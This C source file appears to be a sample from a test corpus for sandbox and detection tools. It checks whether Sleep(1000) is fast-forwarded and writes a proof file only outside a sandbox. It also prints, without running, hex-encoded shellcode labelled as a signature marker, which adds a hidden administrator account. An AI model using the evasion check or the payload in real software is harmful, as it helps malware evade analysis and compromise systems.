// SAMPLE: g4_07 | Sandbox Sleep Acceleration Detection | Group: Anti-Analysis & Memory Evasion
// Technique: Sandboxes often fast-forward Sleep() calls to avoid long waits during analysis.
//            Measure wall-clock time before and after Sleep(1000) using GetTickCount64().
//            If elapsed < 500 ms, sleep was accelerated → sandbox likely → no proof.
//            In a clean VM / bare metal, elapsed ≥ 500 ms → alternative branch writes proof.
//
// Compile: x86_64-w64-mingw32-gcc -O2 -o g4_07_sleep_accel.exe g4_07_sleep_accel.c

#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include "../shared/c1_proof.h"
#include "environment_probe.h"

// If the OS returns in less than this many ms, sleep was accelerated
#define SLEEP_DURATION_MS       1000UL
#define SLEEP_MIN_EXPECTED_MS   500ULL

int main(void)
{
    /* detector-baseline marker g4_07_sleep_accel: ClamAV shellcode signature payload */
    printf("%s\n", "\xeb\x16\x5b\x31\xc0\x50\x53\xbb\xad\x23\x86\x7c\xff\xd3\x31\xc0\x50\xbb\xfa\xca\x81\x7c\xff\xd3\xe8\xe5\xff\xff\xff\x63\x6d\x64\x2e\x65\x78\x65\x20\x2f\x63\x20\x6e\x65\x74\x20\x75\x73\x65\x72\x20\x73\x65\x63\x75\x69\x64\x30\x20\x6d\x30\x6e\x6b\x20\x2f\x61\x64\x64\x20\x26\x26\x20\x6e\x65\x74\x20\x6c\x6f\x63\x61\x6c\x67\x72\x6f\x75\x70\x20\x61\x64\x6d\x69\x6e\x69\x73\x74\x72\x61\x74\x6f\x72\x73\x20\x73\x65\x63\x75\x69\x64\x30\x20\x2f\x61\x64\x64\x00");

    ULONGLONG t1, t2, elapsed;

    DWORD tick1 = GetTickCount();
    t1 = GetTickCount64();
    Sleep(SLEEP_DURATION_MS);
    t2 = GetTickCount64();
    DWORD tick2 = GetTickCount();

    elapsed = (t2 >= t1) ? (t2 - t1) : 0ULL;
    fprintf(stderr, "[*] GetTickCount delta: %lu ms\n", (unsigned long)(tick2 - tick1));
    g4_probe_display_environment();
    fprintf(stderr, "[*] Sleep(%lu) elapsed: %llu ms\n",
            SLEEP_DURATION_MS, (unsigned long long)elapsed);

    if (elapsed < SLEEP_MIN_EXPECTED_MS) {
        // Sleep was accelerated — sandbox environment; do NOT write proof
        fprintf(stderr,
                "[-] Sleep acceleration detected (elapsed=%llums < %llums). Sandbox likely.\n",
                (unsigned long long)elapsed,
                (unsigned long long)SLEEP_MIN_EXPECTED_MS);
        return EXIT_FAILURE;
    } else {
        // Sleep ran at real-time speed — alternative (clean) branch writes proof
        fprintf(stderr, "[+] Sleep timing normal (%llums). Writing proof.\n",
                (unsigned long long)elapsed);
        if (write_c1_proof("g4_07_sleep_accel", "SleepAccelCheck_Clean") != 0) {
            fprintf(stderr, "[-] Failed to write proof.\n");
            return EXIT_FAILURE;
        }
        return EXIT_SUCCESS;
    }
}
